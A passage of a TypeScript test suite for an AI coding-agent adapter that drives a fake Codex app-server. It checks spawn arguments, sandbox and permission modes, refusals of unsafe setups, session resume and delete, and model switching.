/**
 * CodexAdapter on the scripted in-memory app-server (spec 012 T043a, FR-089..FR-099). `npm run test:runtime`.
 * No process, no Codex, no account, no credits: every child is `scripts/fakes/codex-app-server.ts`.
 * The contract suite (test-adapter-contract.ts) covers the shared behaviour; this file covers what it does not:
 * wire params, the FR-087 refusals, crash, stop, fixtures, and the approval/interrupt wiring.
 */
import { hideHeld } from '../src/main/heldvalues';
import * as assert from 'assert';
import { McpContextTracker } from '../src/main/mcpcontextop';
import { estimateTools } from '../src/shared/mcpcost';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { offeredDescriptors } from '../src/adapters/experimental';
import { CODEX_CAPABILITIES, CODEX_DESCRIPTOR, CodexAdapter, codexChildEnv, linuxSandboxHint, macSandboxHint } from '../src/adapters/codex';
import { CodexMapper } from '../src/adapters/codexMap';
import { CODEX_INITIALIZE_CAPABILITIES, codexProfileArgs, codexSpawnPath, codexWorkspaceRoots } from '../src/adapters/codexModes';
import { PRODUCTION_DESCRIPTORS } from '../src/adapters/descriptors';
import type { AgentEvent, PermissionMode } from '../src/adapters/types';
import { eventProblems } from '../src/adapters/eventguard';
import { FakeCodexServer, fakePid } from './fakes/codex-app-server';
import type { FakeCodexOptions } from './fakes/codex-app-server';
import { tmpDir } from './test-tmp';

const BIN = path.join(os.tmpdir(), 'fake-codex-bin');
/** FR-087: a refusal never offers the widest mode as the way out. */
const noFallback = (e: Error): boolean => !/Allow all/i.test(e.message);
const tmp: string[] = [];
const dir = (): string => {
  const d = tmpDir('durbar-codex-');
  tmp.push(d);
  return d;
};

interface Setup {
  server?: FakeCodexOptions;
  version?: string | undefined;
  binary?: string;
  platform?: string;
  env?: NodeJS.ProcessEnv;
}
function make(s: Setup = {}) {
  const server = new FakeCodexServer(s.server);
  const ad = new CodexAdapter({
    spawn: server.spawn,
    locate: async () => ({ path: s.binary ?? BIN, version: 'version' in s ? s.version : '0.163.0' }),
    platform: s.platform ?? 'linux',
    env: s.env ?? {},
    appVersion: '9.9.9',
    closeGraceMs: 20,
    killGraceMs: 20,
  });
  const events: AgentEvent[] = [];
  ad.onEvent((e) => events.push(e));
  const debug: string[] = [];
  ad.debug = (m) => debug.push(m);
  return { server, ad, events, debug };
}
const strip = (e: unknown): Record<string, unknown> => {
  const { sessionId: _s, timestamp: _t, ...rest } = e as Record<string, unknown>;
  return JSON.parse(JSON.stringify(rest)) as Record<string, unknown>; // undefined fields are not on the wire either
};
const settle = (ms = 5): Promise<void> => new Promise((r) => setTimeout(r, ms));
async function until<T>(what: string, f: () => T | undefined, ms = 1000): Promise<T> {
  const end = Date.now() + ms;
  for (;;) {
    const v = f();
    if (v !== undefined && (v as unknown) !== false) return v; // `false` means "not yet", like undefined (a boolean condition used to pass at once)
    if (Date.now() > end) throw new assert.AssertionError({ message: `timed out waiting for ${what}` });
    await settle(2);
  }
}
const pendingOf = (events: AgentEvent[]) => events.find((e): e is Extract<AgentEvent, { type: 'status' }> => e.type === 'status' && e.status === 'needs-permission' && e.permission?.state === 'pending')?.permission;
/** A promise that must settle soon: a hang is a named failure, never a silent exit. */
async function settles<T>(what: string, p: Promise<T>, ms = 1000): Promise<T> {
  let timer: NodeJS.Timeout | undefined;
  const timeout = new Promise<never>((_, rej) => {
    timer = setTimeout(() => rej(new assert.AssertionError({ message: `${what}: still waiting after ${ms}ms` })), ms);
  });
  try {
    return await Promise.race([p, timeout]);
  } finally {
    if (timer) clearTimeout(timer);
  }
}
const req = (server: FakeCodexServer, method: string, params: unknown, child?: ReturnType<FakeCodexServer['childOfThread']>) => settles(`server request ${method}`, server.serverRequest(method, params, child));
let finished = false;
process.on('beforeExit', () => {
  if (!finished) {
    console.error('codex adapter: did not finish (a promise never settled)');
    process.exitCode = 1;
  }
});
const decisions = (server: FakeCodexServer): unknown[] => server.replies.map((r) => (r.result as { decision?: unknown } | undefined)?.decision);

async function main(): Promise<void> {
  // ---- FR-089: capabilities and optional members
  {
    assert.deepStrictEqual(JSON.parse(JSON.stringify(CODEX_CAPABILITIES)), {
      interrupt: true, resume: true, images: true, models: true, planMode: true, effort: true, modelSwitch: { verified: true, contextTier: false },
      autopilot: { capUnit: 'tokens', attachments: false, planApproval: false, verified: false }, // spec 099 T021
      permissionModes: ['read-only', 'ask', 'allow'], permModeSwitch: 'next-message',
      usage: { tokens: true, costUsd: false, nanoAiu: false }, context: true, caps: false, helpers: true, history: true, mcpStatus: true, mcpToggle: true, mcpStart: 'session', mcpToggleApplies: 'next-message', mcpTools: true, mcpToolFilter: true, mcpContext: 'estimated',
    mcpRestart: false, handoff: true, oneShot: true, accountQuota: true, deleteSession: true, renameSession: 'any', osSandbox: true,
    });
    assert.ok(Object.isFrozen(CODEX_CAPABILITIES) && Object.isFrozen(CODEX_CAPABILITIES.permissionModes) && Object.isFrozen(CODEX_CAPABILITIES.usage), 'capabilities are deeply frozen');
    const { ad } = make();
    for (const m of ['interrupt', 'resolvePermission', 'revokeGrant']) assert.strictEqual(typeof (ad as unknown as Record<string, unknown>)[m], 'function', `${m} is present`);
    for (const m of ['setCap', 'resolveLimit', 'cancelQueuedModel', 'compact']) assert.strictEqual((ad as unknown as Record<string, unknown>)[m], undefined, `${m} is absent`);
    for (const m of ['listModelOptions', 'listPreviousSessions', 'history', 'setPermMode', 'resumeIdOf', 'setModel']) assert.strictEqual(typeof (ad as unknown as Record<string, unknown>)[m], 'function', `${m} is there (FR-141..FR-144)`);
    assert.strictEqual(ad.capabilities, CODEX_CAPABILITIES);
    // D1 option B: described, but not in the production list.
    assert.strictEqual(CODEX_DESCRIPTOR.capabilities, CODEX_CAPABILITIES);
    assert.ok(CODEX_DESCRIPTOR.create() instanceof CodexAdapter);
    assert.ok(!PRODUCTION_DESCRIPTORS.some((d) => d.id === 'codex'), 'codex is not a production descriptor');
    assert.ok(offeredDescriptors({}).includes(CODEX_DESCRIPTOR), 'codex is offered next to Copilot (FR-135/FR-145)');
  }

  // ---- FR-090 / criterion 2: argv, no shell, handshake order
  {
    const env = { SOME_VAR: 'visible-to-child' };
    const { server, ad } = make({ env });
    const ws = dir();
    const sid = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
    assert.strictEqual(server.spawns.length, 1, 'one child for one session');
    const sp = server.spawns[0];
    assert.strictEqual(sp.file, BIN);
    assert.deepStrictEqual(sp.args, ['app-server', ...codexProfileArgs()], 'argv is exactly app-server plus the profile args');
    assert.strictEqual(sp.options.shell, false, 'no shell');
    assert.strictEqual(sp.options.cwd, ws);
    assert.deepStrictEqual(sp.options.env, env, 'the child gets the injected environment');
    const methods = server.wire.map((w) => w.method);
    assert.deepStrictEqual(methods, ['initialize', 'initialized', 'thread/start'], 'initialize, initialized, then thread/start (a quiet start reads the MCP list with its first message, FR-147)');
    const init = server.requests('initialize')[0].params as Record<string, unknown>;
    assert.deepStrictEqual(init.capabilities, CODEX_INITIALIZE_CAPABILITIES);
    assert.deepStrictEqual(init.clientInfo, { name: 'agent_durbar', title: 'Agent Durbar', version: '9.9.9' });
    assert.strictEqual(server.requests('initialized')[0].id, undefined, 'initialized is a notification');
    // one child per session (D2)
    const sid2 = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
    assert.strictEqual(server.spawns.length, 2);
    assert.notStrictEqual(sid, sid2);
    await ad.dispose();
    await server.flush();
    assert.deepStrictEqual(server.live, [], 'dispose leaves no child');
  }

  // ---- FR-091 / criterion 3: thread/start and turn/start fields per mode, with two session folders
  {
    const a = dir();
    const b = dir();
    const wsFile = path.join(dir(), 'x.code-workspace');
    fs.writeFileSync(wsFile, JSON.stringify({ folders: [{ path: a }, { path: b }] }));
    const roots = codexWorkspaceRoots([a, a, b], fs.realpathSync.native);
    assert.strictEqual(roots.length, 2);
    for (const mode of ['read-only', 'ask', 'allow'] as PermissionMode[]) {
      const { server, ad } = make();
      const sid = await ad.start({ workspace: wsFile, permissionMode: mode, quiet: true });
      const ts = server.requests('thread/start')[0].params as Record<string, unknown>;
      if (mode === 'allow') {
        assert.deepStrictEqual(ts, { cwd: a, approvalPolicy: 'never', sandbox: 'danger-full-access' });
      } else {
        assert.deepStrictEqual(ts, { cwd: fs.realpathSync.native(a), approvalPolicy: mode === 'ask' ? 'on-request' : 'never', permissions: 'durbar_ro', runtimeWorkspaceRoots: roots });
        assert.ok(!('sandbox' in ts), `${mode}: no sandbox key on thread/start`);
      }
      await ad.send(sid, { text: 'hello', attachments: [{ path: path.join(a, 'p.png'), kind: 'image' }, { path: path.join(a, 'n.txt'), kind: 'file' }] });
      await server.flush();
      const tp = server.requests('turn/start')[0].params as Record<string, unknown>;
      assert.strictEqual(tp.threadId, sid);
      assert.deepStrictEqual(tp.input, [
        { type: 'text', text: 'hello' },
        { type: 'text', text: `Attached file: ${path.join(a, 'n.txt')}` },
        { type: 'localImage', path: path.join(a, 'p.png') },
      ]);
      if (mode === 'allow') {
        assert.deepStrictEqual(tp.sandboxPolicy, { type: 'dangerFullAccess' });
        assert.ok(!('permissions' in tp) && !('sandbox' in tp) && !('runtimeWorkspaceRoots' in tp), 'allow: no permissions, no sandbox string, no roots on turn/start');
        assert.strictEqual(tp.approvalPolicy, 'never');
      } else {
        assert.strictEqual(tp.permissions, 'durbar_ro');
        assert.deepStrictEqual(tp.runtimeWorkspaceRoots, roots);
        assert.ok(!('sandbox' in tp) && !('sandboxPolicy' in tp), `${mode}: no sandbox key and no sandboxPolicy on turn/start`);
        assert.strictEqual(tp.approvalPolicy, mode === 'ask' ? 'on-request' : 'never');
      }
      await ad.dispose();
    }
    // an unknown mode is Read-only (constitution III)
    const { server, ad } = make();
    await ad.start({ workspace: a, permissionMode: 'bogus' as unknown as PermissionMode, quiet: true });
    const ts = server.requests('thread/start')[0].params as Record<string, unknown>;
    assert.strictEqual(ts.permissions, 'durbar_ro');
    assert.ok(!('sandbox' in ts));
    await ad.dispose();
  }

  // ---- FR-091 / criterion 3 (FR-087, D4): refusals. Read-only and Ask first are refused; Allow all still starts.
  {
    const ws = dir();
    const rootDir = path.parse(os.tmpdir()).root;
    const cases: Array<{ name: string; setup: Setup; workspace?: string; reason: RegExp; allowSpawns?: number }> = [
      { name: 'an old version', setup: { version: '0.162.0' }, reason: /too old.*Upgrade Codex/ },
      { name: 'a pre-release of the minimum', setup: { version: '0.163.0-alpha.1' }, reason: /too old/ },
      { name: 'an unreadable version', setup: { version: undefined }, reason: /version could not be read/ },
      { name: 'no experimentalApi', setup: { server: { initialize: 'refuse-experimental' } }, reason: /experimental API/, allowSpawns: 2 },
      { name: 'win32 unelevated', setup: { platform: 'win32' }, reason: /Windows/ },
      { name: 'an empty roots list', setup: {}, workspace: rootDir, reason: /no folder/ },
    ];
    for (const c of cases) {
      for (const mode of ['read-only', 'ask'] as PermissionMode[]) {
        const { server, ad, events } = make(c.setup);
        await assert.rejects(() => ad.start({ workspace: c.workspace ?? ws, permissionMode: mode, quiet: false }), (e: Error) => c.reason.test(e.message) && noFallback(e), `${c.name} / ${mode}: refused with its reason and no Allow all fallback`);
        await server.flush();
        await settle();
        assert.strictEqual(server.requests('thread/start').length, 0, `${c.name} / ${mode}: no thread/start was sent`);
        if (c.name === 'no experimentalApi') assert.strictEqual(server.spawns.length, 1, `${mode}: no second child for a limited mode`);
        assert.deepStrictEqual(server.live, [], `${c.name} / ${mode}: no child is left running`);
        assert.deepStrictEqual(events, [], `${c.name} / ${mode}: a refused start emits no event`);
        assert.strictEqual(ad.isLive('thr_1'), false);
      }
      const { server, ad } = make(c.setup);
      const sid = await ad.start({ workspace: c.workspace ?? ws, permissionMode: 'allow', quiet: true });
      assert.ok(ad.isLive(sid), `${c.name}: Allow all still starts`);
      const ts = server.requests('thread/start')[0].params as Record<string, unknown>;
      assert.strictEqual(ts.sandbox, 'danger-full-access');
      assert.ok(!('permissions' in ts));
      assert.strictEqual(server.spawns.length, c.allowSpawns ?? 1, `${c.name}: Allow all spawn count`);
      if (c.name === 'no experimentalApi') {
        assert.ok(server.spawns[0].child.exited, 'the first child (refused handshake) was closed');
        assert.deepStrictEqual(server.requests('initialize').map((w) => (w.params as Record<string, unknown>).capabilities !== undefined), [true, false], 'the retry carries no experimental capability');
      }
      await ad.dispose();
    }
    // D4: a .cmd/.bat shim is refused in every mode, Allow all included, with the advice; nothing is spawned
    for (const binary of ['C:\\Users\\x\\AppData\\Roaming\\npm\\codex.CMD', '/opt/codex.bat']) {
      for (const mode of ['read-only', 'ask', 'allow'] as PermissionMode[]) {
        const { server, ad, events } = make({ binary });
        await assert.rejects(() => ad.start({ workspace: ws, permissionMode: mode }), (e: Error) => /\.cmd launcher/.test(e.message) && e.message.includes('native codex.exe'), `${binary} / ${mode}: refused with the advice`);
        assert.strictEqual(server.spawns.length, 0, `${binary} / ${mode}: nothing spawned`);
        assert.deepStrictEqual(events, []);
      }
    }
    // FR-162 (#660, openai/codex#41493): the RESOLVED codex is spawned (macOS current_exe() is the unresolved link, unreadable
    // under the read-limited seatbelt profile), for sessions and probes alike; the install root stays the resolved folder
    {
      const LINK = '/opt/homebrew/bin/codex';
      const REAL = '/opt/homebrew/Caskroom/codex/0.163.0/bin/codex';
      const NPM_LINK = '/usr/local/bin/codex';
      const NPM_REAL = '/usr/local/lib/node_modules/@openai/codex/bin/codex.js';
      const links: Record<string, string> = { [LINK]: REAL, [NPM_LINK]: NPM_REAL, 'C:\\tools\\codex.exe': 'D:\\pkg\\codex\\codex.exe', 'C:\\tools\\codex': 'C:\\npm\\node_modules\\@openai\\codex\\bin\\codex.js', '/usr/bin/codex': '/opt/x/codex.cmd' };
      const fakeReal = (p: string): string => {
        if (p in links) return links[p];
        if (Object.values(links).includes(p) || p.startsWith(ws) || p.startsWith(os.tmpdir())) return fs.existsSync(p) ? fs.realpathSync.native(p) : p;
        throw Object.assign(new Error(`ENOENT: ${p}`), { code: 'ENOENT' });
      };
      const mk = (binary: string, platform = 'darwin') => {
        const server = new FakeCodexServer();
        const ad = new CodexAdapter({ spawn: server.spawn, locate: async () => ({ path: binary, version: '0.163.0' }), platform, env: {}, realpath: fakeReal, closeGraceMs: 20, killGraceMs: 20 });
        return { server, ad };
      };
      const profileOf = (args: readonly string[]): string => args.find((a) => a.startsWith('permissions.durbar_ro.filesystem=')) ?? '';
      for (const mode of ['read-only', 'ask', 'allow'] as PermissionMode[]) {
        const { server, ad } = mk(LINK);
        await ad.start({ workspace: ws, permissionMode: mode });
        assert.strictEqual(server.spawns[0].file, REAL, `${mode}: the resolved Homebrew binary is spawned, not the link`);
        assert.notStrictEqual(server.spawns[0].file, LINK);
        const prof = profileOf(server.spawns[0].args as string[]);
        assert.ok(prof.includes('"/opt/homebrew/Caskroom/codex/0.163.0"="read"'), `${mode}: the install root is the resolved folder: ${prof}`);
        assert.ok(!prof.includes('/opt/homebrew/bin'), `${mode}: the profile is not widened to the link's folder`);
        await ad.dispose();
      }
      {
        // a probe (previous sessions) spawns the resolved path too
        const { server, ad } = mk(LINK);
        await ad.listPreviousSessions(ws).catch(() => undefined);
        assert.ok(server.spawns.length >= 1 && server.spawns.every((x) => x.file === REAL), 'probes spawn the resolved binary');
        await ad.dispose();
      }
      {
        // npm: the link resolves to bin/codex.js, spawned as it is on macOS and Linux (shebang); install root = the package
        for (const platform of ['darwin', 'linux']) {
          const { server, ad } = mk(NPM_LINK, platform);
          await ad.start({ workspace: ws, permissionMode: 'read-only' });
          assert.strictEqual(server.spawns[0].file, NPM_REAL, `${platform}: npm codex.js spawned`);
          assert.ok(profileOf(server.spawns[0].args as string[]).includes('"/usr/local/lib/node_modules/@openai/codex"="read"'));
          await ad.dispose();
        }
      }
      {
        // a link that resolves to a .cmd/.bat is refused like the shim itself (D4), nothing spawned
        const { server, ad } = mk('/usr/bin/codex', 'linux');
        await assert.rejects(() => ad.start({ workspace: ws, permissionMode: 'allow' }), /\.cmd launcher/);
        await assert.rejects(() => ad.listPreviousSessions(ws), /not found/);
        assert.strictEqual(server.spawns.length, 0, 'a resolved shim is never spawned');
      }
      // the pure helper: Windows takes only a resolved .exe; an unresolvable path stays as located
      assert.strictEqual(codexSpawnPath(LINK, fakeReal, 'darwin'), REAL);
      assert.strictEqual(codexSpawnPath('C:\\tools\\codex.exe', fakeReal, 'win32'), 'D:\\pkg\\codex\\codex.exe', 'win32: a resolved .exe is used');
      assert.strictEqual(codexSpawnPath('C:\\tools\\codex', fakeReal, 'win32'), 'C:\\tools\\codex', 'win32: a resolved codex.js is not spawned (no launcher), the located path stays');
      assert.strictEqual(codexSpawnPath('/nowhere/codex', fakeReal, 'darwin'), '/nowhere/codex', 'unresolvable: located path');
      assert.strictEqual(codexSpawnPath(LINK, () => 'a\0b', 'darwin'), LINK, 'a NUL in the resolved path is not used');
    }
    // session folders are resolved through the injected realpath: a symlink to the filesystem root is dropped
    {
      const root = path.parse(os.tmpdir()).root;
      const seen: string[] = [];
      const mk = () => {
        const server = new FakeCodexServer();
        const ad = new CodexAdapter({ spawn: server.spawn, locate: async () => ({ path: BIN, version: '0.163.0' }), platform: 'linux', env: {}, realpath: (p) => (seen.push(p), root) });
        return { server, ad };
      };
      for (const mode of ['read-only', 'ask'] as PermissionMode[]) {
        const { server, ad } = mk();
        await assert.rejects(() => ad.start({ workspace: ws, permissionMode: mode }), (e: Error) => /no folder/.test(e.message) && /Add the project folder itself/.test(e.message) && noFallback(e), `${mode}: a folder that is a link to the root leaves no roots`);
        assert.strictEqual(server.spawns.length, 0);
      }
      assert.ok(seen.length > 0, 'the resolver was called');
      const { server, ad } = mk();
      const sid = await ad.start({ workspace: ws, permissionMode: 'allow', quiet: true });
      assert.ok(ad.isLive(sid), 'Allow all does not need roots');
      assert.ok(!('runtimeWorkspaceRoots' in (server.requests('thread/start')[0].params as object)));
      await ad.dispose();
    }
    // a failing handshake (any reason) never starts, in any mode
    for (const mode of ['read-only', 'ask', 'allow'] as PermissionMode[]) {
      const { server, ad } = make({ server: { initialize: 'error' } });
      await assert.rejects(() => ad.start({ workspace: ws, permissionMode: mode }), /./, `a failing initialize rejects in ${mode}`);
      await server.flush();
      await settle();
      assert.deepStrictEqual(server.live, [], 'no child is left after a failed handshake');
      assert.strictEqual(server.requests('thread/start').length, 0);
      if (mode !== 'allow') assert.strictEqual(server.spawns.length, 1, `${mode}: a failing initialize is never retried (no Allow all retry)`);
    }
    // thread/start answers with an error on `permissions` (Windows without the elevated sandbox): refuse, never retry weaker
    for (const mode of ['read-only', 'ask'] as PermissionMode[]) {
      const { server, ad } = make({ server: { refusePermissions: true } });
      await assert.rejects(() => ad.start({ workspace: ws, permissionMode: mode }), (e: Error) => /refused the session settings/.test(e.message) && noFallback(e));
      await server.flush();
      await settle();
      assert.strictEqual(server.requests('thread/start').length, 1, `${mode}: thread/start is sent once, never retried`);
      assert.ok(server.requests('thread/start').every((w) => !('sandbox' in (w.params as object))), `${mode}: never retried with a sandbox`);
      assert.deepStrictEqual(server.live, []);
    }
    // Codex not found
    {
      const server = new FakeCodexServer();
      const ad = new CodexAdapter({ spawn: server.spawn, locate: async () => undefined, platform: 'linux', env: {} });
      await assert.rejects(() => ad.start({ workspace: ws, permissionMode: 'allow' }), /not found/);
      assert.strictEqual(server.spawns.length, 0);
    }
    // FR-093 resume (T043b): read the stored thread first (real Codex 0.163 rewrites the folder on resume), then resume on a fresh child
    {
      const { server, ad, events } = make();
      await assert.rejects(() => ad.start({ workspace: ws, resumeSessionId: 'thr_x' }), /could not be found/, 'an unknown thread is an error, not a new thread');
      assert.strictEqual(server.requests('thread/start').length, 0, 'never a new thread instead');
      await assert.rejects(() => ad.start({ workspace: ws, resumeSessionId: '../x' }), /not a Codex session id/);
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
      server.save(sid);
      await ad.stop(sid);
      const spawnsBefore = server.spawns.length;
      const again = await ad.start({ workspace: ws, permissionMode: 'read-only', resumeSessionId: sid, quiet: true });
      assert.strictEqual(again, sid, 'the resumed session keeps the thread id');
      assert.strictEqual(server.spawns.length, spawnsBefore + 1, 'a fresh child');
      const order = server.wire.filter((w) => w.method === 'thread/read' || w.method === 'thread/resume').map((w) => w.method);
      assert.deepStrictEqual(order.slice(-2), ['thread/read', 'thread/resume'], 'read, then resume');
      const rp = server.requests('thread/resume').pop()!.params as Record<string, unknown>;
      assert.strictEqual(rp.threadId, sid); assert.strictEqual(rp.excludeTurns, true);
      assert.ok(Array.isArray(rp.runtimeWorkspaceRoots), 'the same limited roots as a new thread');
      events.length = 0;
      await ad.send(again, { text: 'hi' });
      await server.flush();
      assert.ok(events.some((e) => e.type === 'status' && e.status === 'idle'), 'the resumed thread runs turns');
      await ad.stop(again);
      // another folder: refused before resume, and the thread keeps its folder
      const other = dir();
      const resumes = server.requests('thread/resume').length;
      await assert.rejects(() => ad.start({ workspace: other, permissionMode: 'read-only', resumeSessionId: sid, quiet: true }), /another folder/);
      assert.strictEqual(server.requests('thread/resume').length, resumes, 'no thread/resume was sent');
      assert.strictEqual(server.threads.get(sid), fs.realpathSync.native(ws), 'the stored folder is unchanged (native realpath, as the adapter uses: long names on Windows)');
      await ad.dispose();
    }
    // Spec 006 FR-028: thread/delete on a probe; a live thread (by Durbar id or thread id) and a bad id are refused before any request
    {
      const { server, ad } = make();
      assert.strictEqual(ad.capabilities.deleteSession, true);
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', sessionId: 'durbar-x', quiet: true }); // a Durbar id that is not the thread id
      const thread = ad.resumeIdOf!(sid) as string;
      assert.notStrictEqual(thread, sid, 'the Durbar id differs from the thread id');
      await assert.rejects(() => ad.deleteSession!(sid), /open/);
      await assert.rejects(() => ad.deleteSession!(thread), /open/, 'the thread id of a live session is refused too');
      for (const bad of ['../x', '..\\x', 'C:\\x', '/abs', '', 'a'.repeat(101), 'a\u0000b']) await assert.rejects(() => ad.deleteSession!(bad), /not a session id/, JSON.stringify(bad));
      assert.strictEqual(server.requests('thread/delete').length, 0, 'nothing was sent for a live or malformed id');
      await ad.stop(sid);
      await ad.deleteSession!(thread);
      assert.deepStrictEqual(server.requests('thread/delete').map((r) => r.params), [{ threadId: thread }], 'one thread/delete with the thread id');
      assert.ok(!(await ad.listPreviousSessions!(ws)).some((p) => p.id === thread), 'gone from the list');
      await assert.rejects(() => ad.deleteSession!(thread), /no rollout/, 'an error from Codex is passed on');
      await ad.dispose();
    }
    // FR-141 / FR-142: previous sessions, history and models through a short-lived probe child; model and effort on each turn
    {
      const { server, ad, events } = make();
      const models = await ad.listModelOptions!();
      assert.deepStrictEqual(models.map((m) => m.id), ['gpt-6.1-sol', 'gpt-6-luna'], "Codex's default first");
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', model: 'gpt-6-luna', reasoningEffort: 'low', quiet: true });
      assert.deepStrictEqual((await ad.listPreviousSessions!(ws)).map((p) => p.id).includes(sid), false, 'an open session is not a previous one');
      await ad.send(sid, { text: 'hi' });
      await server.flush();
      const tp = server.requests('turn/start').pop()!.params as Record<string, unknown>;
      assert.deepStrictEqual([tp.model, tp.effort], ['gpt-6-luna', 'low'], 'model and effort go with the turn');
      // spec 030 FR-039/FR-040: a switch applies from the next turn on the same thread, with a `model` event
      const ev0 = events.length;
      assert.deepStrictEqual((await ad.setModel!(sid, { model: 'gpt-6.1-sol', effort: 'high' })).status, 'applied');
      const me = events.slice(ev0).find((e) => e.type === 'model') as { model: string; previousModel?: string; effort?: string; cause: string } | undefined;
      assert.deepStrictEqual(me && [me.model, me.previousModel, me.effort, me.cause], ['gpt-6.1-sol', 'gpt-6-luna', 'high', 'user']);
      assert.strictEqual((await ad.setModel!(sid, { model: 'claude-opus-5-5' })).status, 'rejected', 'not a Codex model');
      assert.strictEqual((await ad.setModel!(sid, { model: 'gpt-6.1-sol', effort: 'Very High!' })).status, 'rejected', 'bad effort shape');
      await ad.send(sid, { text: 'again' });
      await server.flush();
      const tp2 = server.requests('turn/start').pop()!.params as Record<string, unknown>;
      assert.deepStrictEqual([tp2.model, tp2.effort, tp2.threadId], ['gpt-6.1-sol', 'high', tp.threadId], 'the next turn uses the new model on the same thread');
      // spec 030 FR-060: the picker's choices one after another, each a whole request: the next turn has them all, in either order
      await ad.setModel!(sid, { model: 'gpt-6-luna', contextTier: 'default', effort: 'high' });
      await ad.setModel!(sid, { model: 'gpt-6-luna', contextTier: 'default', effort: 'low' });
      await ad.send(sid, { text: 'effort after model' });
      await server.flush();
      const tpA = server.requests('turn/start').pop()!.params as Record<string, unknown>;
      assert.deepStrictEqual([tpA.model, tpA.effort], ['gpt-6-luna', 'low'], 'effort after model');
      await ad.setModel!(sid, { model: 'gpt-6-luna', contextTier: 'default', effort: 'high' });
      await ad.setModel!(sid, { model: 'gpt-6.1-sol', contextTier: 'default', effort: 'high' });
      await ad.send(sid, { text: 'model after effort' });
      await server.flush();
      const tpB = server.requests('turn/start').pop()!.params as Record<string, unknown>;
      assert.deepStrictEqual([tpB.model, tpB.effort], ['gpt-6.1-sol', 'high'], 'model after effort');
      assert.strictEqual((await ad.setModel!(sid, { model: 'auto', effort: null })).status, 'applied');
      await ad.send(sid, { text: 'third' });
      await server.flush();
      const tp3 = server.requests('turn/start').pop()!.params as Record<string, unknown>;
      assert.ok(!('model' in tp3) && !('effort' in tp3), 'auto with no effort: Codex chooses');
      await ad.stop(sid);
      const prev = await ad.listPreviousSessions!(ws);
      assert.ok(prev.some((p) => p.id === sid), 'listed after stop');
      assert.ok(!(await ad.listPreviousSessions!(dir())).some((p) => p.id === sid), 'not in another folder');
      assert.deepStrictEqual((await ad.history!(sid)).items, [], 'history of a thread with no turns');
      const live = server.spawns.filter((s) => (s.args as string[]).includes('app-server')).length;
      assert.ok(live >= 4, 'probes are their own children');
      const s2 = await ad.start({ workspace: ws, permissionMode: 'read-only', model: 'haiku', quiet: true });
      await ad.send(s2, { text: 'x' }); await server.flush();
      assert.strictEqual((server.requests('turn/start').pop()!.params as Record<string, unknown>).model, undefined, 'a non-Codex model id is not sent');
      await ad.dispose();
    }
    // FR-093 profile check: in Read-only a resumed thread that reports a wider sandbox is refused
    {
      const { server, ad } = make({ server: { resumeSandbox: { type: 'dangerFullAccess' } } });
      const sid = await ad.start({ workspace: ws, permissionMode: 'read-only', quiet: true });
      server.save(sid);
      await ad.stop(sid);
      await assert.rejects(() => ad.start({ workspace: ws, permissionMode: 'read-only', resumeSessionId: sid, quiet: true }), /wider sandbox/);
      assert.strictEqual(await ad.start({ workspace: ws, permissionMode: 'allow', resumeSessionId: sid, quiet: true }), sid, 'Allow all accepts it');
      await ad.dispose();
    }
  }

  // ---- FR-092 / FR-094: session ids, send, turn order
  {
    const ws = dir();
    const { server, ad, events } = make();
    const sid = await ad.start({ workspace: ws, permissionMode: 'read-only' });
    assert.strictEqual(sid, 'thr_1', 'the Durbar session id is the thread id');
    assert.deepStrictEqual(events.filter((e) => e.type !== 'mcp' && e.type !== 'sandbox').map((e) => [e.type, (e as { intent?: string }).intent]), [['status', `Ready in ${ws}`]], 'a loud start says Ready once (the thread/started idle is not doubled)');
    await server.flush();
    assert.strictEqual(events.filter((e) => e.type !== 'mcp' && e.type !== 'sandbox').length, 1);
    const named = await ad.start({ workspace: ws, sessionId: 'agent-7', permissionMode: 'read-only', quiet: true });
    assert.strictEqual(named, 'agent-7', 'a caller-named id is kept');
    await ad.send(named, { text: 'x' });
    await server.flush();
    assert.strictEqual((server.requests('turn/start')[0].params as { threadId: string }).threadId, 'thr_2', 'the wire uses the thread id');
    await assert.rejects(() => ad.start({ workspace: ws, sessionId: 'agent-7' }), /already running/);
    // send to unknown / stopped rejects and emits nothing
    const before = events.length;
    await assert.rejects(() => ad.send('nope', { text: 'x' }));
    assert.strictEqual(events.length, before);
    // the turn begins with working, then the mapper's events
    events.length = 0;
    await ad.send(sid, { text: 'go' });
    assert.ok(events[0].type === 'status' && events[0].status === 'working', 'working comes first');
    await server.flush();
    const last = events[events.length - 1];
    assert.ok(last.type === 'status' && last.status === 'idle', 'the turn ends idle');
    // a rejected turn/start shows an error, then rejects
    const bad = make();
    const s2 = await bad.ad.start({ workspace: ws, quiet: true });
    bad.server.threads.delete(s2);
    bad.events.length = 0;
    await assert.rejects(() => bad.ad.send(s2, { text: 'x' }), /thread not found/);
    assert.ok(bad.events.some((e) => e.type === 'status' && e.status === 'error'), 'a refused turn/start reports an error status');
    await ad.dispose();
    await bad.ad.dispose();
  }

  // ---- FR-093 groundwork: the mapper can adopt a thread that never announced itself
  {
    const out: unknown[] = [];
    const m = new CodexMapper((b) => out.push(b));
    m.map({ method: 'turn/started', params: { threadId: 'thr_z', turn: { id: 't' } } });
    assert.deepStrictEqual(out, [], 'before adoption a notification naming a thread is dropped');
    m.adopt('thr_z', '/w');
    assert.strictEqual(m.threadId, 'thr_z');
    assert.deepStrictEqual(out, [], 'adopt emits nothing');
    m.map({ method: 'turn/started', params: { threadId: 'thr_z', turn: { id: 't' } } });
    assert.strictEqual(out.length, 1, 'after adoption the thread is mapped');
    m.adopt('thr_other');
    assert.strictEqual(m.threadId, 'thr_z', 'a mapper that follows a thread is never re-pointed');
  }

  // ---- FR-096 / criterion 7 (stop part): pending is denied via stopped, wire cancel, unsubscribe, stdin closed, stopped last
  {
    const ws = dir();
    const { server, ad, events } = make({ server: { holdTurn: true } });
    const sid = await ad.start({ workspace: ws, permissionMode: 'ask', quiet: true });
    await ad.send(sid, { text: 'go' });
    await server.flush();
    const child = server.childOfThread(sid)!;
    const rep = req(server, 'item/fileChange/requestApproval', { threadId: sid, itemId: 'fc_1', changes: [{ path: path.join(ws, 'a.txt') }] }, child);
    await until('the pending state', () => pendingOf(events));
    events.length = 0;
    await ad.stop(sid);
    const r = await settles('the reply to the request pending at stop', rep);
